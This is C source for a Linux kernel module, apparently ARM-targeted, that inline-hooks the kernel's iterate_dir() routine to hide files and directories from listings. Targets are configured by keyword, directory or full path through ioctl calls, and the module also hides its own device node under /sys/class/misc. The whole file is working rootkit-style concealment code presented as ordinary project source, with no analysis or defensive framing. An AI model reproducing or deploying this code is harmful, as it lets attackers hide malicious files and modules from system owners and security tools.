// SPDX-License-Identifier: GPL-2.0
/*
 * File / directory entry hiding.
 *
 * iterate_dir() is inline-hooked; when the listing directory matches a rule
 * the dir_context actor is swapped for our filter, which drops matching
 * names and forwards everything else to the original actor.
 */
#include "twt_internal.h"

#define FH_MAX_RULES 64
#define FH_CTX_SLOTS 32

struct twt_fh_slot {
	bool used;
	struct dir_context *ctx;
	filldir_t orig;
	bool single_match;
	bool self_match;
	char dir[256];
};

static struct {
	struct mutex lock;
	struct twt_hook hook;
	char dir[TWT_FILE_HIDE_DIRECTORY_MAX];
	char keyword[TWT_FILE_HIDE_KEYWORD_MAX];
	u32 enabled;
	char rules[FH_MAX_RULES][FH_MAX_PATHNAME];
	int rule_count;
	struct twt_fh_slot slots[FH_CTX_SLOTS];
	spinlock_t slot_lock;
} twt_fh = {
	.lock = __MUTEX_INITIALIZER(twt_fh.lock),
	.slot_lock = __SPIN_LOCK_UNLOCKED(twt_fh.slot_lock),
};

static struct twt_fh_slot *twt_fh_alloc_slot(void)
{
	unsigned long flags;
	struct twt_fh_slot *s = NULL;
	int i;

	spin_lock_irqsave(&twt_fh.slot_lock, flags);
	for (i = 0; i < FH_CTX_SLOTS; i++) {
		if (!twt_fh.slots[i].used) {
			s = &twt_fh.slots[i];
			s->used = true;
			s->ctx = NULL;
			s->orig = NULL;
			s->single_match = false;
			s->self_match = false;
			s->dir[0] = '\0';
			break;
		}
	}
	spin_unlock_irqrestore(&twt_fh.slot_lock, flags);
	return s;
}

static void twt_fh_free_slot(struct twt_fh_slot *s)
{
	unsigned long flags;

	spin_lock_irqsave(&twt_fh.slot_lock, flags);
	s->used = false;
	s->ctx = NULL;
	spin_unlock_irqrestore(&twt_fh.slot_lock, flags);
}

static struct twt_fh_slot *twt_fh_find_slot(struct dir_context *ctx)
{
	unsigned long flags;
	struct twt_fh_slot *s = NULL;
	int i;

	spin_lock_irqsave(&twt_fh.slot_lock, flags);
	for (i = 0; i < FH_CTX_SLOTS; i++) {
		if (twt_fh.slots[i].used && twt_fh.slots[i].ctx == ctx) {
			s = &twt_fh.slots[i];
			break;
		}
	}
	spin_unlock_irqrestore(&twt_fh.slot_lock, flags);
	return s;
}

static bool twt_kw_match(const char *name, int namlen, const char *kw)
{
	int kl = (int)strlen(kw);
	int i, j;

	if (kl <= 0 || kl > namlen)
		return false;
	for (i = 0; i + kl <= namlen; i++) {
		for (j = 0; j < kl; j++) {
			if (name[i + j] != kw[j])
				break;
		}
		if (j == kl)
			return true;
	}
	return false;
}

static bool twt_should_hide(struct twt_fh_slot *slot, const char *name,
			    int namlen)
{
	char full[512];
	int i, len;

	if (slot->self_match) {
		const char *nn = twt_node_name();

		if (nn && (int)strlen(nn) == namlen &&
		    strncmp(name, nn, namlen) == 0)
			return true;
	}

	if (slot->single_match && twt_fh.keyword[0] &&
	    twt_kw_match(name, namlen, twt_fh.keyword))
		return true;

	if (twt_fh.rule_count > 0 && slot->dir[0]) {
		len = snprintf(full, sizeof(full), "%s/%.*s", slot->dir,
			       namlen, name);
		if (len > 0 && len < (int)sizeof(full)) {
			for (i = 0; i < twt_fh.rule_count; i++) {
				if (strlen(twt_fh.rules[i]) == (size_t)len &&
				    strcmp(twt_fh.rules[i], full) == 0)
					return true;
			}
		}
	}
	return false;
}

static int twt_fh_actor(struct dir_context *ctx, const char *name, int namlen,
			loff_t offset, u64 ino, unsigned int d_type)
{
	struct twt_fh_slot *slot = twt_fh_find_slot(ctx);

	if (!slot)
		return 0;
	if (twt_should_hide(slot, name, namlen))
		return 0;
	if (!slot->orig)
		return 0;
	return slot->orig(ctx, name, namlen, offset, ino, d_type);
}

static int twt_iterate_dir_hook(struct file *file, struct dir_context *ctx)
{
	struct twt_fh_slot *slot = NULL;
	/*
	 * ctx->actor is const on hardened 4.14 trees, so we cannot swap the
	 * caller's actor in place.  Instead we hand the original iterate_dir
	 * a stack copy whose actor is our filter, and copy .pos back after.
	 */
	struct dir_context nctx = {
		.actor = twt_fh_actor,
		.pos = ctx ? ctx->pos : 0,
	};
	char *pathbuf = NULL;
	int hide_single = 0, hide_self = 0, hide_rules = 0;
	long ret;

	if (file && ctx && ctx->actor) {
		pathbuf = kmalloc(PATH_MAX, GFP_KERNEL);
		if (pathbuf) {
			char *p = d_path(&file->f_path, pathbuf, PATH_MAX);

			if (!IS_ERR(p)) {
				if (twt_fh.enabled && twt_fh.dir[0] &&
				    strcmp(p, twt_fh.dir) == 0)
					hide_single = 1;
				if (twt_fh.rule_count > 0)
					hide_rules = 1;
				if (twt_node_is_misc() &&
				    strcmp(p, "/sys/class/misc") == 0)
					hide_self = 1;

				if (hide_single || hide_rules || hide_self) {
					slot = twt_fh_alloc_slot();
					if (slot) {
						slot->ctx = &nctx;
						slot->orig = ctx->actor;
						slot->single_match = hide_single;
						slot->self_match = hide_self;
						strlcpy(slot->dir, p,
							sizeof(slot->dir));
					}
				}
			}
		}
	}

	if (slot) {
		ret = twt_blr2(twt_fh.hook.tramp, (unsigned long)file,
			       (unsigned long)&nctx);
		ctx->pos = nctx.pos;
		twt_fh_free_slot(slot);
	} else {
		ret = twt_blr2(twt_fh.hook.tramp, (unsigned long)file,
			       (unsigned long)ctx);
	}
	kfree(pathbuf);
	return (int)ret;
}

int twt_fh_ensure_hook(void)
{
	unsigned long fn;
	int ret = 0;

	if (twt_fh.hook.installed)
		return 0;
	fn = twt_sym_get(TWT_SYM_ITERATE_DIR);
	if (!fn)
		return -ENOENT;

	mutex_lock(&twt_fh.lock);
	if (!twt_fh.hook.installed) {
		ret = twt_hook_install(&twt_fh.hook, fn, twt_iterate_dir_hook);
	}
	mutex_unlock(&twt_fh.lock);
	return ret;
}

static long twt_fh_set(unsigned long arg)
{
	struct twt_file_hide_config cfg;
	size_t dl, kl;

	if (copy_from_user(&cfg, (void __user *)arg, sizeof(cfg)))
		return -EFAULT;

	dl = strnlen(cfg.directory, sizeof(cfg.directory));
	kl = strnlen(cfg.keyword, sizeof(cfg.keyword));
	if (dl >= sizeof(cfg.directory) || kl >= sizeof(cfg.keyword))
		return -ENAMETOOLONG;

	mutex_lock(&twt_fh.lock);
	memset(twt_fh.dir, 0, sizeof(twt_fh.dir));
	memset(twt_fh.keyword, 0, sizeof(twt_fh.keyword));
	memcpy(twt_fh.dir, cfg.directory, dl);
	memcpy(twt_fh.keyword, cfg.keyword, kl);
	twt_fh.enabled = cfg.enabled ? 1 : 0;
	mutex_unlock(&twt_fh.lock);
	return 0;
}

static long twt_fh_status(unsigned long arg)
{
	struct twt_file_hide_status st;

	memset(&st, 0, sizeof(st));
	mutex_lock(&twt_fh.lock);
	memcpy(st.directory, twt_fh.dir, sizeof(st.directory));
	memcpy(st.keyword, twt_fh.keyword, sizeof(st.keyword));
	st.enabled = twt_fh.enabled;
	st.hook_active = twt_fh.hook.installed ? 1 : 0;
	mutex_unlock(&twt_fh.lock);

	if (copy_to_user((void __user *)arg, &st, sizeof(st)))
		return -EFAULT;
	return 0;
}

static long twt_fh_add_path(unsigned long arg)
{
	struct fh_path_request req;
	size_t len;
	int i;

	if (copy_from_user(&req, (void __user *)arg, sizeof(req)))
		return -EFAULT;
	len = strnlen(req.pathname, sizeof(req.pathname));
	if (len == 0 || len >= sizeof(req.pathname))
		return -EINVAL;

	mutex_lock(&twt_fh.lock);
	for (i = 0; i < twt_fh.rule_count; i++) {
		if (strncmp(twt_fh.rules[i], req.pathname, len) == 0 &&
		    strlen(twt_fh.rules[i]) == len) {
			mutex_unlock(&twt_fh.lock);
			return 0;
		}
	}
	if (twt_fh.rule_count >= FH_MAX_RULES) {
		mutex_unlock(&twt_fh.lock);
		return -ENOSPC;
	}
	memcpy(twt_fh.rules[twt_fh.rule_count], req.pathname, len);
	twt_fh.rules[twt_fh.rule_count][len] = '\0';
	twt_fh.rule_count++;
	mutex_unlock(&twt_fh.lock);
	return 0;
}

static long twt_fh_del_path(unsigned long arg)
{
	struct fh_path_request req;
	size_t len;
	int i, found = -1;

	if (copy_from_user(&req, (void __user *)arg, sizeof(req)))
		return -EFAULT;
	len = strnlen(req.pathname, sizeof(req.pathname));
	if (len == 0 || len >= sizeof(req.pathname))
		return -EINVAL;

	mutex_lock(&twt_fh.lock);
	for (i = 0; i < twt_fh.rule_count; i++) {
		if (strlen(twt_fh.rules[i]) == len &&
		    strncmp(twt_fh.rules[i], req.pathname, len) == 0) {
			found = i;
			break;
		}
	}
	if (found >= 0) {
		for (i = found; i < twt_fh.rule_count - 1; i++)
			memcpy(twt_fh.rules[i], twt_fh.rules[i + 1],
			       sizeof(twt_fh.rules[0]));
		twt_fh.rule_count--;
	}
	mutex_unlock(&twt_fh.lock);
	return found >= 0 ? 0 : -ENOENT;
}

static long twt_fh_get_counts(unsigned long arg)
{
	struct fh_counts c;

	memset(&c, 0, sizeof(c));
	mutex_lock(&twt_fh.lock);
	c.path_count = (__u32)twt_fh.rule_count;
	c.hooks_installed = twt_fh.hook.installed ? 1 : 0;
	mutex_unlock(&twt_fh.lock);
	if (copy_to_user((void __user *)arg, &c, sizeof(c)))
		return -EFAULT;
	return 0;
}

long twt_fh_ioctl(unsigned int nr, unsigned long arg)
{
	switch (nr) {
	case TWT_NR_FILE_HIDE_INIT:
		return twt_fh_ensure_hook();
	case TWT_NR_FILE_HIDE_SET:
		return twt_fh_set(arg);
	case TWT_NR_FILE_HIDE_CLEAR:
		mutex_lock(&twt_fh.lock);
		memset(twt_fh.dir, 0, sizeof(twt_fh.dir));
		memset(twt_fh.keyword, 0, sizeof(twt_fh.keyword));
		twt_fh.enabled = 0;
		mutex_unlock(&twt_fh.lock);
		return 0;
	case TWT_NR_FILE_HIDE_STATUS:
		return twt_fh_status(arg);
	case TWT_NR_FH_ADD_PATH:
		return twt_fh_add_path(arg);
	case TWT_NR_FH_DEL_PATH:
		return twt_fh_del_path(arg);
	case TWT_NR_FH_CLEAR_ALL:
		mutex_lock(&twt_fh.lock);
		twt_fh.rule_count = 0;
		mutex_unlock(&twt_fh.lock);
		return 0;
	case TWT_NR_FH_GET_COUNTS:
		return twt_fh_get_counts(arg);
	default:
		return -ENOTTY;
	}
}

void twt_fh_module_exit(void)
{
	if (twt_fh.hook.installed)
		twt_hook_remove(&twt_fh.hook);
}
